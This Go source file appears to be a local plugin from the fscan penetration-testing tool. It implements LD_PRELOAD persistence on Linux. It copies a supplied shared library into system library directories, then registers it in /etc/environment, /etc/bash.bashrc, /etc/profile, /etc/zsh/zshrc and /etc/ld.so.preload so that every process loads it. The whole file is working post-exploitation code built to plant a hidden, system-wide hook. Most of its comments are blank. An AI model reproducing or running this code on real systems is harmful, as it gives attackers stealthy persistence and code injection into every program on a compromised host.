//go:build (plugin_ldpreload || !plugin_selective) && linux && !no_local

package local

import (
	"context"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"

	"github.com/shadow1ng/fscan/common"
	"github.com/shadow1ng/fscan/common/i18n"
	"github.com/shadow1ng/fscan/plugins"
)

// LDPreloadPlugin LD_PRELOAD
//
// -
// -
// -
type LDPreloadPlugin struct {
	plugins.BasePlugin
}

// NewLDPreloadPlugin LD_PRELOAD
func NewLDPreloadPlugin() *LDPreloadPlugin {
	return &LDPreloadPlugin{
		BasePlugin: plugins.NewBasePlugin("ldpreload"),
	}
}

// Scan LD_PRELOAD -
func (p *LDPreloadPlugin) Scan(ctx context.Context, info *common.HostInfo, config *common.Config, state *common.State) *plugins.Result {
	var output strings.Builder

	if runtime.GOOS != "linux" {
		output.WriteString("LD_PRELOADLinux\n")
		return &plugins.Result{
			Success: false,
			Output:  output.String(),
			Error:   fmt.Errorf(": %s", runtime.GOOS),
		}
	}

	// config
	targetFile := config.PersistenceTargetFile
	if targetFile == "" {
		output.WriteString(" -persistence-file \n")
		return &plugins.Result{
			Success: false,
			Output:  output.String(),
			Error:   fmt.Errorf(""),
		}
	}

	//
	if _, err := os.Stat(targetFile); os.IsNotExist(err) {
		output.WriteString(fmt.Sprintf(": %s\n", targetFile))
		return &plugins.Result{
			Success: false,
			Output:  output.String(),
			Error:   err,
		}
	}

	//
	if !p.isValidFile(targetFile) {
		output.WriteString(fmt.Sprintf(" .so : %s\n", targetFile))
		return &plugins.Result{
			Success: false,
			Output:  output.String(),
			Error:   fmt.Errorf(""),
		}
	}

	output.WriteString("=== LD_PRELOAD ===\n")
	output.WriteString(fmt.Sprintf(": %s\n", targetFile))
	output.WriteString(fmt.Sprintf(": %s\n\n", runtime.GOOS))

	var successCount int

	// 1.
	systemPath, err := p.copyToSystemPath(targetFile)
	if err != nil {
		output.WriteString(fmt.Sprintf("✗ : %v\n", err))
	} else {
		output.WriteString(fmt.Sprintf("✓ : %s\n", systemPath))
		successCount++
	}

	// 2.
	err = p.addToEnvironment(systemPath)
	if err != nil {
		output.WriteString(fmt.Sprintf("✗ : %v\n", err))
	} else {
		output.WriteString("✓ \n")
		successCount++
	}

	// 3. shell
	shellConfigs, err := p.addToShellConfigs(systemPath)
	if err != nil {
		output.WriteString(fmt.Sprintf("✗ shell: %v\n", err))
	} else {
		output.WriteString(fmt.Sprintf("✓ shell: %s\n", strings.Join(shellConfigs, ", ")))
		successCount++
	}

	// 4.
	err = p.createLdConfig(systemPath)
	if err != nil {
		output.WriteString(fmt.Sprintf("✗ ld: %v\n", err))
	} else {
		output.WriteString("✓ ld\n")
		successCount++
	}

	//
	output.WriteString(fmt.Sprintf("\nLD_PRELOAD: (%d) (%d)\n", successCount, 4))

	if successCount > 0 {
		common.LogSuccess(i18n.Tr("ldpreload_success", successCount))
	}

	return &plugins.Result{
		Success: successCount > 0,
		Output:  output.String(),
		Error:   nil,
	}
}

// copyToSystemPath
func (p *LDPreloadPlugin) copyToSystemPath(targetFile string) (string, error) {
	//
	systemDirs := []string{
		"/usr/lib/x86_64-linux-gnu",
		"/usr/lib64",
		"/usr/lib",
		"/lib/x86_64-linux-gnu",
		"/lib64",
		"/lib",
	}

	var targetDir string
	for _, dir := range systemDirs {
		if _, err := os.Stat(dir); err == nil {
			targetDir = dir
			break
		}
	}

	if targetDir == "" {
		return "", fmt.Errorf("")
	}

	//
	basename := filepath.Base(targetFile)
	if !strings.HasPrefix(basename, "lib") {
		basename = "lib" + basename
	}
	if !strings.HasSuffix(basename, ".so") {
		basename = strings.TrimSuffix(basename, filepath.Ext(basename)) + ".so"
	}

	targetPath := filepath.Join(targetDir, basename)

	//
	err := p.copyFile(targetFile, targetPath)
	if err != nil {
		return "", err
	}

	//
	_ = os.Chmod(targetPath, 0755)

	return targetPath, nil
}

// copyFile
func (p *LDPreloadPlugin) copyFile(src, dst string) error {
	cmd := exec.Command("cp", src, dst)
	return cmd.Run()
}

// addToEnvironment
func (p *LDPreloadPlugin) addToEnvironment(libPath string) error {
	envFile := "/etc/environment"

	//
	content := ""
	if data, err := os.ReadFile(envFile); err == nil {
		content = string(data)
	}

	//
	ldPreloadLine := fmt.Sprintf("LD_PRELOAD=\"%s\"", libPath)
	if strings.Contains(content, libPath) {
		return nil //
	}

	//
	if !strings.HasSuffix(content, "\n") && content != "" {
		content += "\n"
	}
	content += ldPreloadLine + "\n"

	//
	return os.WriteFile(envFile, []byte(content), 0644)
}

// addToShellConfigs shell
func (p *LDPreloadPlugin) addToShellConfigs(libPath string) ([]string, error) {
	configFiles := []string{
		"/etc/bash.bashrc",
		"/etc/profile",
		"/etc/zsh/zshrc",
	}

	ldPreloadLine := fmt.Sprintf("export LD_PRELOAD=\"%s:$LD_PRELOAD\"", libPath)
	var modified []string

	for _, configFile := range configFiles {
		if _, err := os.Stat(configFile); os.IsNotExist(err) {
			continue
		}

		//
		content := ""
		if data, err := os.ReadFile(configFile); err == nil {
			content = string(data)
		}

		//
		if strings.Contains(content, libPath) {
			continue
		}

		//
		if !strings.HasSuffix(content, "\n") && content != "" {
			content += "\n"
		}
		content += ldPreloadLine + "\n"

		//
		if err := os.WriteFile(configFile, []byte(content), 0644); err == nil {
			modified = append(modified, configFile)
		}
	}

	if len(modified) == 0 {
		return nil, fmt.Errorf("shell")
	}

	return modified, nil
}

// createLdConfig ld
func (p *LDPreloadPlugin) createLdConfig(libPath string) error {
	configFile := "/etc/ld.so.preload"

	//
	content := ""
	if data, err := os.ReadFile(configFile); err == nil {
		content = string(data)
	}

	//
	if strings.Contains(content, libPath) {
		return nil
	}

	//
	if !strings.HasSuffix(content, "\n") && content != "" {
		content += "\n"
	}
	content += libPath + "\n"

	//
	return os.WriteFile(configFile, []byte(content), 0644)
}

// isValidFile
func (p *LDPreloadPlugin) isValidFile(filePath string) bool {
	ext := strings.ToLower(filepath.Ext(filePath))

	//
	if ext == ".so" || ext == ".elf" {
		return true
	}

	// ELF
	file, err := os.Open(filePath)
	if err != nil {
		return false
	}
	defer func() { _ = file.Close() }()

	header := make([]byte, 4)
	if n, err := file.Read(header); err != nil || n < 4 {
		return false
	}

	// ELF: 0x7f 0x45 0x4c 0x46
	return header[0] == 0x7f && header[1] == 0x45 && header[2] == 0x4c && header[3] == 0x46
}

func init() {
	RegisterLocalPlugin("ldpreload", func() Plugin {
		return NewLDPreloadPlugin()
	})
}
